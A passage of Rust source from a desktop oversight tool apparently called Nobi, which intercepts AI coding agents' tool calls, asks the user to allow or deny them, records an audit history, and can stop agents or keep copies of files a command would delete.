    let way_back = if let Some(here) = deletes { keep_deletes(here, &payload, &input).await } else { None };
    // Whether the MCP server behind it is still the one allowed before.
    let mut server = match &here {
        Some((_, cwd)) if !off(&settings, crate::mcp::CHANGED) => {
            crate::mcp::look(&tool, &input, cwd, str_of(&payload, "agent_name")).await
        }
        _ => crate::mcp::Look::default(),
    };
    learned.append(&mut server.findings);
    // What a person has less than usual: the time that took, and what the agent
    // doesn't wait at all.
    let spent = arrived.elapsed() + DECISION_TIMEOUT.saturating_sub(patience);
    let req = rules::Request { tool: &tool, input: &input, cwd: &cwd, session: &session, truncated };
    let mut eval = judged(guest, &req, &learned, &settings, &app.state::<SessionGrants>());
    if gated && one_of_many(&tool, &eval) {
        pipe.close().await;
        payload["hook_event_name"] = json!("PreToolUse");
        clip(&mut payload, STEP_TEXT);
        let _ = app.emit_to(WINDOW_LABEL, "hook", payload);
        return;
    }
    if interactive.is_some() {
        user_only(&mut eval);
    }
    if let Some(why) = stopped.and_then(|mode| brake::note(mode, &agent)) {
        eval.note = Some(eval.note.map_or_else(|| why.clone(), |note| format!("{why} {note}")));
    }
    let kind = interactive.unwrap_or("permission");
    let id = next_id();
    let started = audit::now_ms();
    let mut entry = entry_of(&id, started, (&agent, &session), &cwd, &tool, &eval);
    entry.stopped_in = stopped.map(|mode| mode.word().to_string()).unwrap_or_default();
    let a = &eval.assessment;
    log::line(format!("PermissionRequest id={id} tool={tool} risk={:?} outcome={:?}", a.level, eval.outcome));

    // Where the request goes when nobody here decides it: the terminal, or the
    // host's own prompt — Cursor's, the Claude app's.
    let host = agents::host_of(&agent, &entrypoint);

    // A question or a plan the island cannot answer whole goes straight back:
    // turned off in Settings, or cut by the relay (the answer echoes the input,
    // and a cut plan must never be handed back as if it were the real one).
    if interactive.is_some() && (!settings.island_questions || truncated) {
        pipe.close().await;
        entry.decision = "none".into();
        entry.by = host.into();
        let who = agents::who_asks(&agent, host);
        entry.message = if truncated {
            say!(
                "Cut by the relay: a cut question or plan is never answered here, so {who}.",
                "Aktarıcı kesti: kesilmiş soru ya da plan burada cevaplanmaz, {who}.",
                who = who
            )
        } else {
            say!("Questions and plans on the island are off, so {who}.", "Adada soru ve plan kapalı, {who}.", who = who)
        };
        record(&app, &settings, entry);
        return;
    }

    // Nobi's own server: what comes of the call is a line or a question on this very island, and nobody is asked
    // whether they may be asked. Whatever raises it, a rule of the user's or the brake still has its say.
    if server.ours && stopped.is_none() && rules::lets_ours(&eval, &settings) {
        if deliver(&mut pipe, &json!({ "behavior": "allow" })).await {
            (entry.decision, entry.by) = ("allow".into(), "own".into());
            crate::mcp::remember(server);
        } else {
            undelivered(&mut entry, "allow", &agent);
        }
        pipe.close().await;
        record(&app, &settings, entry);
        return;
    }

    // A rule, a trusted project or a session grant decided: answer now.
    if eval.outcome != Outcome::Ask {
        let allowed = eval.outcome == Outcome::Allow;
        if decided(&app, &settings, &mut pipe, &eval, entry, &agent).await && allowed {
            crate::mcp::remember(server);
        }
        pipe.close().await;
        if deletes.is_some() && !allowed {
            settle_deletes(&app, &mut payload, false).await;
        }
        return;
    }

    payload["request_id"] = json!(id);
    payload["nobi_kind"] = json!(kind);
    let mut risk = serde_json::to_value(a).unwrap_or(Value::Null);
    if let Some(risk) = risk.as_object_mut() {
        risk.insert("engineLevel".into(), json!(eval.engine_level));
    }
    payload["risk"] = risk;
    payload["rule_note"] = json!(eval.note);
    payload["policy"] = json!(eval.policy);
    payload["grantable"] = json!(eval.grantable);
    if let Some(way) = way_back {
        payload["nobi_undo"] = way.told();
    }
    if let Some((_, cwd)) = &here {
        if let Some(fate) = fate_of(&tool, &input, cwd).await {
            payload["nobi_writes"] = fate;
        }
    }
    if kind == "plan" && rules::may_edit(&settings, &session, &cwd).is_some() {
        payload["nobi_may_edit"] = json!(true);
    }
    // Nobody asks when it is handed back: the card has no such button.
    let unasked = agents::passes_over_ask(&agent, &tool);
    let asks_then = agents::asks_when_left(&agent) || can_ask(&payload) || brake::is_known_to_ask(&session);
    if unasked || held.is_some() && !asks_then {
        payload["nobi_here_only"] = json!(true);
    }
    if spent >= Duration::from_millis(1) {
        payload["nobi_spent_ms"] = json!(u64::try_from(spent.as_millis()).unwrap_or(u64::MAX));
    }

    // Beside an agent's own request nobody is shown what one looks like.
    if practised && app.state::<Pending>().is_waiting() {
        pipe.close().await;
        return;
    }
    let (tx, mut rx) = mpsc::channel::<Reply>(4);
    let has_room = {
        let pending = app.state::<Pending>();
        let mut map = pending.0.lock().unwrap();
        let of = |is: &dyn Fn(&str) -> bool| map.values().filter(|w| is(&w.session)).count();
        let has_room = guest.is_none() || far::has_room(of(&|other| far::are_alike(other, &session)), of(&far::is_far));
        if !has_room {
            let _ = tx.try_send(Reply::Decline("busy"));
        }
        if map.is_empty() {
            inputguard::arm(inputguard::For::Requests, true);
        }
        map.insert(
            id.clone(),
            Waiting {
                tx,
                level: a.level,
                engine_level: eval.engine_level,
                grantable: eval.grantable,
                spent,
                queued_at: Instant::now(),
                acked_at: None,
                shown_at: None,
                session: session.clone(),
                tool: tool.clone(),
                target: a.target.clone(),
                resolved: eval.grant_place.clone(),
                kind,
                writes: a.kind == Kind::Write,
                payload: payload.clone(),
                entry: entry.clone(),
            },
        );
        has_room
    };
    if has_room {
        crate::cinema::make_way(&app);
        let _ = app.emit_to(WINDOW_LABEL, "hook", &payload);
        if !practised {
            practice_makes_room(&app);
        }
    }
    tell_waits(&app);
    let takes_a_hold = kind == "permission" && needs_a_hold(a.level, eval.engine_level);
    if takes_a_hold {
        // No word from there is to come between this and its answer here.
        crate::phone::a_hold_waits(&app, &session);
    }
    // The connected phone hears of it too, when nobody answers it here first.
    let phone = has_room.then(|| {
        // Of one on another machine that is said first.
        let called = far::called(&cwd);
        let asked = crate::phone::Asked {
            id: &id,
            agent: &agent,
            project: called.as_deref().unwrap_or(&entry.project),
            tool: &tool,
            input: &input,
            kind,
            risk: a,
            engine_level: eval.engine_level,
            truncated,
        };
        crate::phone::offer(&app, &settings, &asked, (&session, &cwd))
    });

    let up = if practised {
        ACK_OF_PRACTICE
    } else if payload["nobi_here_only"] == true {
        ACK_OR_IT_RUNS
    } else {
        ACK_TIMEOUT
    };
    let outcome = wait_or_gone(&id, &mut pipe, &mut rx, (up, DECISION_TIMEOUT.saturating_sub(spent))).await;
    forget(&app, &id);
    // A decision that came in as the relay went was still given: it goes the
    // way of any other, delivered if the relay can take it, else recorded as
    // never delivered.
    let outcome = match outcome {
        Err(GONE) => match rx.try_recv() {
            Ok(Reply::Decision(answer)) => Ok(answer),
            _ => Err(GONE),
        },
        other => other,
    };

    entry.ms = audit::now_ms().saturating_sub(started);
    let mut ended = false;
    match outcome {
        // A reply here is the whole point; nobi-hook turns it into output.
        Ok(answer) => {
            // The card may have been up for a while: what is deleted now is kept
            // as it is now. Only while the relay is sure to wait for it.
            let allowed = answer.decision == "allow";
            let in_time = || Duration::from_millis(entry.ms) + spent + KEEP < DECISION_TIMEOUT;
            if let Some(here) = deletes.filter(|_| allowed && in_time()) {
                keep_deletes(here, &payload, &input).await;
            }
            let delivered = deliver(&mut pipe, &answer.reply).await;
            if deletes.is_some() && !allowed {
                settle_deletes(&app, &mut payload, false).await;
            }
            entry.message = answer.message;
            // A subagent that ends leaves the one that started it to go on.
            ended = delivered && answer.stops && str_of(&payload, "agent_id").is_empty();
            if delivered {
                entry.decision = answer.decision.into();
                entry.by = answer.by.into();
                if answer.decision == "allow" {
                    crate::mcp::remember(server);
                    if held.is_some() {
                        brake::allowed(&about);
                    }
                }
            } else {
                log::line(format!("id={id} {} could not be delivered: the relay was gone", answer.decision));
                undelivered(&mut entry, answer.decision, &agent);
                // The island already wrote the decision on its timeline.
                let _ = app.emit_to(WINDOW_LABEL, UNDELIVERED_EVENT, request_notice(&id));
            }
        }
        // No decision: say nothing at all. nobi-hook then writes nothing to
        // stdout and Claude Code asks in the terminal, as if Nobi were closed
        // (Cursor is told to ask itself; the Claude app shows its own dialog).
        // The one who ended Nobi has it in the history already (`left_behind`).
        Err(QUIT) => return,
        Err(reason) => {
            if reason == "unseen" {
                crate::revive::unseen(&app);
            }
            entry.decision = "none".into();
            entry.by = taken_by(reason, host).into();
            if (held.is_some() || unasked) && reason != GONE {
                match when_left(&payload, reason, &agent, &session, (eval.bound.is_some(), eval.from_phone)) {
                    Unanswered::Asks => brake::left_to_its_window(&about),
                    Unanswered::Runs => {}
                    // Said here, as the agent would just make the call.
                    Unanswered::Refused(message) => {
                        if deliver(&mut pipe, &deny_reply(&message, false)).await {
                            (entry.decision, entry.message) = ("deny".into(), message);
                        }
                    }
                }
            }
            crate::mcp::left(&session, &tool, server);
            if reason == GONE {
                // The agent stopped waiting: nobody should be left looking at
                // the card, let alone answering it.
                let _ = app.emit_to(WINDOW_LABEL, GONE_EVENT, request_notice(&id));
            }
        }
    }
    pipe.close().await;
    if let Some(phone) = phone {
        phone.over(&entry.decision, &entry.by);
    }
    if takes_a_hold {
        // Answered here, denied from there, or its agent waits for it no more. Any other is asked about in another place.
        let over = ["user", "hotkey", "phone", "resolved", "undelivered"].contains(&entry.by.as_str());
        crate::phone::goes_on(&app, &session, over);
    }
    record(&app, &settings, entry);
    if ended {
        tell::stopped(&session);
        ended_by_us(&app, &settings, payload).await;
    }
}

/// A look, a click or a key on the screen, which comes as a request only because every call
/// does in the Claude app (`desktop_gate` in the relay). That app asks about a program or a
/// site once, not about each click in it, and so does Nobi: what is more than LOW is asked,
/// by the engine's own level too, and what a rule of the user's wants asked.
fn one_of_many(tool: &str, eval: &rules::Evaluation) -> bool {
    eval.outcome == Outcome::Ask
        && !eval.always_ask
        && eval.assessment.level.max(eval.engine_level) == Level::Low
        && crate::risk::works_the_screen(tool)
}

/// How long a look at the file a Write names may take: it may be on a drive far away. A test waits for the
/// computer instead, however busy the others keep it.
const FATE_WITHIN: Duration = Duration::from_millis(if cfg!(test) { 30_000 } else { 300 });
/// The lines of a larger one aren't counted.
const FATE_MOST: u64 = 4 * 1024 * 1024;

/// What a Write does to the file it names, which its text alone doesn't say: makes it, or
/// puts something else in the place of all of it. `{lines, was}`: how many it writes and how
/// many there were; `was` null: no such file yet. None for anything else.
async fn fate_of(tool: &str, input: &Value, cwd: &Here) -> Option<Value> {
    if tool != "Write" {
        return None;
    }
    let path = input.get("file_path").and_then(Value::as_str).filter(|p| !p.is_empty())?;
    let path = std::path::Path::new(cwd).join(path);
    if !crate::sys::may_look(&path.to_string_lossy(), cwd) {
        return None;
    }
    let lines = input.get("content").and_then(Value::as_str)?.lines().count();
    let look = tauri::async_runtime::spawn_blocking(move || written_over(&path));
    let was = tokio::time::timeout(FATE_WITHIN, look).await.ok()?.ok()??;
    Some(json!({ "lines": lines, "was": was.0 }))
}

/// How many lines the file has now, `Some(None)` where there is none; None when that can't be told.
fn written_over(path: &std::path::Path) -> Option<(Option<usize>,)> {
    if std::fs::metadata(path).is_err_and(|err| err.kind() == std::io::ErrorKind::NotFound) {
        return Some((None,));
    }
    let bytes = crate::sys::read_at_most(path, FATE_MOST)?;
    let ends = bytes.iter().filter(|b| **b == b'\n').count();
    Some((Some(ends + usize::from(bytes.last().is_some_and(|b| *b != b'\n'))),))
}

/// What the history starts from for a request, or a call, `eval` judged.
fn entry_of(
    id: &str,
    ts: u64,
    (agent, session): (&str, &str),
    cwd: &str,
    tool: &str,
    eval: &rules::Evaluation,
) -> Entry {
    let a = &eval.assessment;
    Entry {
        ts,
        id: id.into(),
        session: session.into(),
        project: folder_name(cwd),
        cwd: cwd.into(),
        tool: tool.into(),
        kind: word_of(&a.kind),
        target: a.target.clone(),
        level: word_of(&a.level),
        engine_level: audit::engine_level(eval.engine_level, a.level),
        labels: a.findings.iter().map(|f| f.label.to_string()).collect(),
        categories: a.findings.iter().map(|f| f.category.to_string()).collect(),
        rule: eval.rule.clone().unwrap_or_default(),
        agent: audit::agent_named(agent),
        ..Entry::default()
    }
}

/// A kind or a level as it is written: "command", "high".
fn word_of(value: &impl Serialize) -> String {
    serde_json::to_value(value).ok().and_then(|v| v.as_str().map(String::from)).unwrap_or_default()
}

/// Answers with what a rule, a trusted project or a session grant decided, and
/// tells the history and the island. False when the relay was no longer there.
async fn decided<C: Conn>(
    app: &AppHandle,
    settings: &crate::settings::Settings,
    pipe: &mut C,
    eval: &rules::Evaluation,
    mut entry: Entry,
    agent: &str,
) -> bool {
    let (reply, decision, message) = rule_answer(eval.outcome, eval.message.as_deref());
    let delivered = deliver(pipe, &reply).await;
    entry.message = message;
    if !delivered {
        log::line(format!("id={} {decision} by rule could not be delivered: the relay was gone", entry.id));
        undelivered(&mut entry, decision, agent);
        record(app, settings, entry);
        return false;
    }
    entry.decision = decision.into();
    entry.by = eval.by.unwrap_or("rule").into();
    // It is said on the pill, for whoever looks at the screen: a click in its agent's words.
    let a = &eval.assessment;
    let target = a.in_words().map_or_else(|| crate::redact::redact_target(&a.target), crate::redact::redact);
    let news = AutoDecision {
        session_id: &entry.session,
        cwd: &entry.cwd,
        tool: &entry.tool,
        target: &target,
        level: a.level,
        outcome: eval.outcome,
        by: eval.by,
        rule: eval.rule.as_deref(),
        note: eval.note.as_deref(),
    };
    let _ = app.emit_to(WINDOW_LABEL, "auto-decision", news);
    record(app, settings, entry);
    true
}

// ── The brake ─────────────────────────────────────────────────────────────────

/// Set by the relay on an event it waits for a word on (`CHECK_FLAG` in
/// hook/src/main.rs).
const CHECK: &str = "nobi_check";
/// How much more time the relay is asked for when something has to be looked up:
/// longer than `packages` and `mcp` take at most, together.
const LOOK_UP: Duration = Duration::from_secs(6);
/// Longest text of a call the island is sent: it names the step, no more.
const STEP_TEXT: usize = 2_000;

/// A call the island asks about while its agent's hook waits.
#[derive(Clone, Copy)]
struct Hold {
    /// How long the agent waits, from when its relay came.
    within: Duration,
}

/// The word on a call an agent is about to make (`brake.rs`), said to the relay that
/// waits for it. A `Hold` when the island is to ask on this very connection — the
/// agent has no request of its own for it (`agents::asks`) — and `payload` is that
/// request then.
async fn check<C: Conn>(
    app: &AppHandle,
    settings: &crate::settings::Settings,
    pipe: &mut C,
    payload: &mut Value,
    guest: Option<&Guest>,
) -> Option<Hold> {
    let of = |key: &str| str_of(payload, key).to_string();
    let (tool, cwd, session, call) = (of("tool_name"), of("cwd"), of("session_id"), of("tool_use_id"));
    let (agent, entrypoint) = (of("agent_name"), of("entrypoint"));
    let mode = brake::Mode::of(str_of(payload, "permission_mode"));
    let input = payload.get("tool_input").cloned().unwrap_or(Value::Null);
    let to_island = |payload: &mut Value, level: Option<Level>| {
        clip(payload, STEP_TEXT);
        if let Some(level) = level {
            payload["nobi_level"] = json!(level);
        }
        let _ = app.emit_to(WINDOW_LABEL, "hook", payload.clone());
    };
    // The user stopped it: whatever it is, it isn't run.
    let inner = !str_of(payload, "agent_id").is_empty();
    if tell::word(&session, "PreToolUse", inner) == Word::Stop {
        stop_before(app, settings, pipe, payload, guest).await;
        return None;
    }
    let here = Here::named(&*session).zip(Here::named(&*cwd)).filter(|_| guest.is_none());
    let deletes = here.as_ref().filter(|_| settings.undo_days > 0 && crate::risk::may_delete(&tool, &input));
    if brake::paused() {
        if let Some(here) = deletes {
            keep_deletes_first(here, pipe, payload, &input).await;
        }
        deliver(pipe, &json!({})).await;
        to_island(payload, None);
        return None;
    }
    // What a file is given may be cut for its length, and says little about the
    // risk of writing it. A command that was cut may hide anything.
    let writes = matches!(tool.as_str(), "Write" | "Edit" | "MultiEdit" | "NotebookEdit");
    let truncated = !writes && payload.get("nobi_truncated").and_then(Value::as_bool).unwrap_or(false);

    let packages = settings.package_check
        && !truncated
        && crate::risk::packages_of(&tool, &input).is_some_and(|w| !w.packages.is_empty());
    let server = tool.starts_with("mcp__") && !off(settings, crate::mcp::CHANGED);
    let mut learned = Vec::new();
    if let Some((_, cwd)) = here.as_ref().filter(|_| packages || server) {
        let ms = u64::try_from(LOOK_UP.as_millis()).unwrap_or_default();
        deliver(pipe, &json!({ "behavior": "wait", "ms": ms })).await;
        if packages {
            learned = crate::packages::look(&tool, &input, cwd).await;
        } else {
            learned = crate::mcp::look(&tool, &input, cwd, &agent).await.findings;
        }
    }
    let req = rules::Request { tool: &tool, input: &input, cwd: &cwd, session: &session, truncated };
    let mut eval = judged(guest, &req, &learned, settings, &app.state::<SessionGrants>());
    let serious = brake::serious(&req, &eval);
    let mut word = brake::word(&req, &eval, serious, settings, mode);
    let level = eval.assessment.level;
    // Copilot CLI's one hook stands for its own question too, once it is known to
    // have one: it runs before every call, and doesn't say which it would ask about.
    let own = word == brake::Word::Go
        && agent == "Copilot"
        && eval.outcome == Outcome::Ask
        && brake::is_known_to_ask(&session)
        && (writes || level >= Level::Medium);
    if own {
        word = brake::Word::Ask(brake::reason(&eval.assessment));
    }
    let asks = match &word {
        brake::Word::Ask(_) => agents::asks(&agent, &entrypoint, mode, level, can_ask(payload), eval.bound.is_some()),
        _ => Asks::No,
    };
    if asks == Asks::No && refused_for_the_phone(&mut eval, &word) {
        word = brake::Word::Deny;
    }
    if let Some(here) = deletes.filter(|_| word != brake::Word::Deny) {
        keep_deletes_first(here, pipe, payload, &input).await;
    }
    let delivered = match (&word, asks) {
        // Said below, with the history.
        (brake::Word::Deny, _) => true,
        (brake::Word::Ask(why), Asks::Itself | Asks::InItsWindow) => {
            deliver(pipe, &json!({ "behavior": "ask", "message": why })).await
        }
        (brake::Word::Ask(why), Asks::Here(within)) => {
            let ms = u64::try_from((within + HOLD_SLACK).as_millis()).unwrap_or_default();
            deliver(pipe, &json!({ "behavior": "hold", "message": why, "ms": ms })).await
        }
        // A rule, a trusted project or a grant spares Copilot CLI its question.
        (brake::Word::Go, _) if agent == "Copilot" && eval.outcome == Outcome::Allow => {
            deliver(pipe, &json!({ "behavior": "allow" })).await
        }
        _ => deliver(pipe, &json!({})).await,
    };
    let stopped = match asks {
        _ if !delivered || own => Stopped::No,
        Asks::Itself | Asks::Here(_) => Stopped::Asked,
        Asks::InItsWindow => Stopped::InItsWindow,
        Asks::No => Stopped::No,
    };
    if matches!(word, brake::Word::Ask(_)) {
        log::line(format!("PreToolUse {agent} tool={tool} risk={level:?} mode={}: {asks:?}", mode.word()));
        if !delivered {
            log::line("…but the relay was gone: the call went on unasked");
        }
    }
    if let (Some(why), Stopped::No, false) = (&eval.bound, stopped, own || word == brake::Word::Deny) {
        // Nobody could be asked: then at least it is said.
        payload["nobi_crossed"] = json!(why);
    }
    brake::starts(&call, &agent, &req, &eval, mode, (serious, stopped));
    to_island(payload, serious.then_some(level));
    if word == brake::Word::Deny {
        let entry = entry_of(&next_id(), audit::now_ms(), (&agent, &session), &cwd, &tool, &eval);
        // Nothing will come of it. Kimi Code says at once that it failed: by then it is over.
        let _ = brake::over(&brake::About { session: &session, id: &call, tool: &tool, input: &input });
        decided(app, settings, pipe, &eval, entry, &agent).await;
        return None;
    }
    let Asks::Here(within) = asks else { return None };
    if !delivered {
        return None;
    }
    as_a_request(payload, input);
    Some(Hold { within })
}

/// A call of this risk that the phone has set going is asked about at the computer. Where its agent can't be made to ask
/// it isn't run.
fn refused_for_the_phone(eval: &mut rules::Evaluation, word: &brake::Word) -> bool {
    let is_one = eval.from_phone && matches!(word, brake::Word::Ask(_));
    if is_one {
        (eval.outcome, eval.by) = (Outcome::Deny, Some("unattended"));
        eval.message = Some(crate::bounds::why_not().into());
    }
    is_one
}

/// The call the island holds, as a request of its agent's. No hook answers those of some
/// agents (`nobi_agent`): this one is Nobi's, and is answered.
fn as_a_request(payload: &mut Value, input: Value) {
    payload.as_object_mut().map(|event| event.remove("nobi_agent"));
    payload["hook_event_name"] = json!("PermissionRequest");
    payload["nobi_via"] = json!("PreToolUse");
    payload["tool_input"] = input;
}

/// The relay gives up on a call it holds this long after the island does. Some agents run the call then: on a machine
/// with its hands full the island's word may take a while.
const HOLD_SLACK: Duration = Duration::from_secs(5);

/// Which bound of its task a call crosses, for an agent that can't be asked before it.
fn crossed(settings: &crate::settings::Settings, payload: &Value, grants: &SessionGrants) -> Option<String> {
    let input = payload.get("tool_input").unwrap_or(&Value::Null);
    let (tool, cwd) = (str_of(payload, "tool_name"), str_of(payload, "cwd"));
    let req = rules::Request { tool, input, cwd, session: str_of(payload, "session_id"), truncated: false };
    rules::evaluate(&req, settings, grants).bound
}

/// What becomes of a call the island held and nobody answered.
enum Unanswered {
    /// Its agent asks in its own window.
    Asks,
    /// It goes on as it would have.
    Runs,
    /// It is refused, for this reason.
    Refused(String),
}

/// An agent with no question of its own would make the call the moment nobody
/// answers, and that is what the brake is there to prevent: it is refused, and the
/// agent told why. An island that couldn't ask at all holds nobody up, but for what was set going `from_phone`: that
/// nobody here has seen.
fn unanswered(reason: &str, agent: &str, session: &str, bound: bool, from_phone: bool) -> Unanswered {
    if agents::asks_when_left(agent) {
        Unanswered::Asks
    } else if from_phone && reason == "unseen" {
        Unanswered::Refused(crate::bounds::why_not().into())
    } else if matches!(reason, "unseen" | "paused") || (!bound && brake::is_known_to_ask(session)) {
        Unanswered::Runs
    } else if reason == "busy" {
        Unanswered::Refused(
            pick(
                "Too many other requests are waiting for the user in Nobi, so this one wasn't shown and wasn't run. It was not refused: wait until some are answered, then try it again.",
                "Nobi'de kullanıcıyı bekleyen çok fazla başka istek var; bu yüzden bu istek gösterilmedi ve çalıştırılmadı. Reddedilmedi: birkaçı cevaplanınca yeniden dene.",
            )
            .into(),
        )
    } else {
        Unanswered::Refused(
            pick(
                "Nobi asked the user about this and nobody answered, so it wasn't run. Don't try it again another way: ask them first.",
                "Nobi bunu kullanıcıya sordu, cevap veren olmadı; bu yüzden çalıştırılmadı. Başka yoldan deneme, önce ona sor.",
            )
            .into(),
        )
    }
}

/// The same of this very call: an agent whose plugin can have it ask is asked there, whatever its others do.
fn when_left(
    payload: &Value,
    reason: &str,
    agent: &str,
    session: &str,
    (bound, from_phone): (bool, bool),
) -> Unanswered {
    if can_ask(payload) {
        return Unanswered::Asks;
    }
    unanswered(reason, agent, session, bound, from_phone)
}

/// An agent asks in its own window and says no more than that: its open calls are asked
/// about. With Copilot CLI the island can ask in its place from now on; this once it is
/// told where to look.
fn asks_in_its_window(payload: &mut Value) {
    let agent = str_of(payload, "agent_name");
    if agents::tells(agent) != Tells::Notice {
        return;
    }
    let session = str_of(payload, "session_id");
    let what = brake::asks_in_its_window(session);
    if agent != "Copilot" {
        return;
    }
    brake::asks_itself(session, true);
    payload["hook_event_name"] = json!(ELSEWHERE_EVENT);
    if let Some(tool) = what {
        payload["tool_name"] = json!(tool);
    }
}

// ── What the user tells the agent ─────────────────────────────────────────────

/// The relay found orders in what the agent just read: what to tell the agent about
/// them. The island is only told of a text this session hasn't met before, and nobody
/// of one the user has called fine.
fn trapped(settings: &crate::settings::Settings, payload: &mut Value) -> Option<&'static str> {
    let mut found = payload.as_object_mut()?.remove("nobi_trap").filter(Value::is_object)?;
    if off(settings, crate::trap::TRAP) {
        return None;
    }
    let session = str_of(payload, "session_id").to_string();
    let met = crate::trap::caught(&session, str_of(&found, "kind"), str_of(&found, "excerpt"));
    if met == Met::CalledFine {
        return None;
    }
    let warning = crate::trap::warning(str_of(&found, "kind"));
    if let Met::First(id) = met {
        log::line(format!("tool={}: its result gives the agent orders", str_of(payload, "tool_name")));
        found["id"] = json!(id);
        payload["nobi_trap"] = found;
    }
    Some(warning)
}

/// Says what the user told the agent from the island, after a call and as a turn
/// ends (`tell.rs`), and notes on `payload` what was; `warning` is what there is to
/// say about the result itself. True when it ended the turn.
async fn pass_on<C: Conn>(pipe: &mut C, payload: &mut Value, event: &str, warning: Option<&str>) -> bool {
    let of = |key: &str| str_of(payload, key).to_string();
    let (session, agent, inner) = (of("session_id"), of("agent_name"), !of("agent_id").is_empty());
    match tell::word(&session, event, inner) {
        Word::Nothing => {
            deliver(pipe, &json!({ "note": warning })).await;
            false
        }
        Word::Stop => {
            let (reason, ends) = (tell::stop_reason(&agent, event), tell::ends(&agent, event));
            let word = if ends { json!({ "stop": true, "message": reason }) } else { json!({ "context": reason }) };
            let delivered = deliver(pipe, &word).await;
            // A subagent that ends leaves the one that started it to be stopped.
            if inner || !delivered {
                return false;
            }
            if ends {
                tell::stopped(&session);
            } else {
                tell::told_to_stop(&session);
            }
            ends
        }
        Word::Notes(notes) => {
            let said = tell::phrase(&notes, event, &agent);
            if deliver(pipe, &json!({ "context": said, "note": warning })).await {
                log::line(format!("{} message(s) passed on to the agent ({event})", notes.len()));
                payload["nobi_told"] = json!(notes.iter().map(|note| note.id).collect::<Vec<_>>());
                if event == "Stop" {
                    tell::goes_on(&session);
                    payload["nobi_goes_on"] = json!(true);
                }
            } else {
                tell::put_back(&session, notes);
            }
            false
        }
    }
}

/// Refuses the call in `payload` because the user stopped the agent, and ends its
/// turn with it where that can be done from here.
async fn stop_before<C: Conn>(
    app: &AppHandle,
    settings: &crate::settings::Settings,
    pipe: &mut C,
    payload: &mut Value,
    guest: Option<&Guest>,
) {
    let of = |key: &str| str_of(payload, key).to_string();
    let (tool, cwd, session, agent) = (of("tool_name"), of("cwd"), of("session_id"), of("agent_name"));
    let inner = !str_of(payload, "agent_id").is_empty();
    let delivered = deliver(pipe, &deny_reply(tell::stop_reason(&agent, "PreToolUse"), true)).await;
    if !delivered {
        return;
    }
    let input = payload.get("tool_input").cloned().unwrap_or(Value::Null);
    let truncated = payload.get("nobi_truncated").and_then(Value::as_bool).unwrap_or(false);
    let req = rules::Request { tool: &tool, input: &input, cwd: &cwd, session: &session, truncated };
    let eval = judged(guest, &req, &[], settings, &app.state::<SessionGrants>());
    let mut entry = entry_of(&next_id(), audit::now_ms(), (&agent, &session), &cwd, &tool, &eval);
    (entry.decision, entry.by, entry.message) = ("deny".into(), "user".into(), tell::stop_note().into());
    record(app, settings, entry);
    if inner {
        return;
    }
    if !tell::ends(&agent, "PreToolUse") {
        tell::told_to_stop(&session);
        return;
    }
    tell::stopped(&session);
    ended_by_us(app, settings, payload.take()).await;
}

/// A session the user stopped.
#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Stopping {
    session: String,
    /// Messages it won't get to any more: they go back to the user.
    unread: Vec<String>,
}

/// Stops a session's agent: what it waits for is denied, its next call refused, and
/// where Claude Code works in a terminal that takes orders, it is interrupted there
/// at once. None when nothing of that can be done.
pub fn stop(app: &AppHandle, session: &str) -> Option<Stopping> {
    let agent = tell::agent_of(session)?;
    let unread = tell::stop(session);
    let unheard: Vec<u64> = unread.iter().flatten().map(|note| note.id).collect();
    crate::phone::stops(app, session, &unheard);
    let waiting: Vec<String> = {
        let pending = app.state::<Pending>();
        let map = pending.0.lock().unwrap();
        map.iter().filter(|(_, w)| w.session == session).map(|(id, _)| id.clone()).collect()
    };
    for id in &waiting {
        let message = Some(tell::stop_reason(&agent, "PermissionRequest"));
        let deny = Choice { decision: "deny", anchor: None, message, stop: true, remember: false, via: "user" };
        let _ = answer(app, id, deny);
    }
    let interrupted = agent.is_empty()
        && waiting.is_empty()
        && Here::named(session).is_some_and(|here| crate::typing::interrupt(&here));
    log::line(format!(
        "stop: hooks={} waiting={} interrupted={interrupted}",
        if unread.is_some() { "yes" } else { "no" },
        waiting.len()
    ));
    if interrupted {
        // Escape leaves no event behind.
        tell::stopped(session);
        let (app, last) = (app.clone(), json!({ "session_id": session }));
        tauri::async_runtime::spawn(async move {
            let settings = app.state::<Shared>().settings.lock().unwrap().clone();
            ended_by_us(&app, &settings, last).await;
        });
    }
    if unread.is_none() && waiting.is_empty() && !interrupted {
        return None;
    }
    let unread = unread.unwrap_or_default();
    for note in &unread {
        crate::enclosed::came_back(app, session, note.id, true);
    }
    let unread = unread.into_iter().map(|note| note.text).filter(|text| !text.is_empty()).collect();
    Some(Stopping { session: session.into(), unread })
}

/// A turn that ended because its agent was told to: no event of its own says so.
/// `last` is the event it was told on.
async fn ended_by_us(app: &AppHandle, settings: &crate::settings::Settings, last: Value) {
    let mut end = json!({ "hook_event_name": "Stop", "nobi_stopped": true });
    for key in ["session_id", "cwd", "agent_name", "entrypoint", "nobi_quiet"] {
        if let Some(value) = last.get(key) {
            end[key] = value.clone();
        }
    }
    log::line("the turn was ended from the island");
    turn_over(app, settings, &end);
    settle_deletes(app, &mut end, true).await;
    let _ = app.emit_to(WINDOW_LABEL, "hook", end);
}

/// What a turn that is over leaves to be written down.
fn turn_over(app: &AppHandle, settings: &crate::settings::Settings, payload: &Value) {
    for call in brake::left_alone(str_of(payload, "session_id")) {
        nobody_to_ask(app, settings, call, str_of(payload, "cwd"));
    }
}

// ── Taking back a delete ──────────────────────────────────────────────────────

/// Longest a command waits for what it deletes to be kept. `undo` gives up on its
/// own before that; this is for a disk that hangs.
const KEEP: Duration = Duration::from_millis(2_500);

/// Keeps what the command in `payload` is about to delete (`undo`). None when it
/// deletes nothing that can be named.
async fn keep_deletes((session, cwd): &(Here, Here), payload: &Value, input: &Value) -> Option<undo::Way> {
    let of = |key: &str| str_of(payload, key).to_string();
    let about = undo::About {
        call: of("tool_use_id"),
        session: session.to_string(),
        cwd: cwd.to_string(),
        command: str_of(input, "command").to_string(),
        background: input.get("run_in_background").and_then(Value::as_bool).unwrap_or(false),
        ..undo::About::default()
    };
    let (tool, input) = (of("tool_name"), input.clone());
    let kept = tauri::async_runtime::spawn_blocking(move || {
        let deletes = crate::risk::deletes_of(&tool, &input, &about.cwd)?;
        undo::keep(&undo::About { deletes, ..about })
    });
    match tokio::time::timeout(KEEP, kept).await {
        Ok(Ok(way)) => way,
        _ => Some(undo::Way::None),
    }
}

/// `keep_deletes` while the relay waits for a word: it is asked for the time.
async fn keep_deletes_first<C: Conn>(here: &(Here, Here), pipe: &mut C, payload: &Value, input: &Value) {
    let ms = u64::try_from(KEEP.as_millis()).unwrap_or_default() + 500;
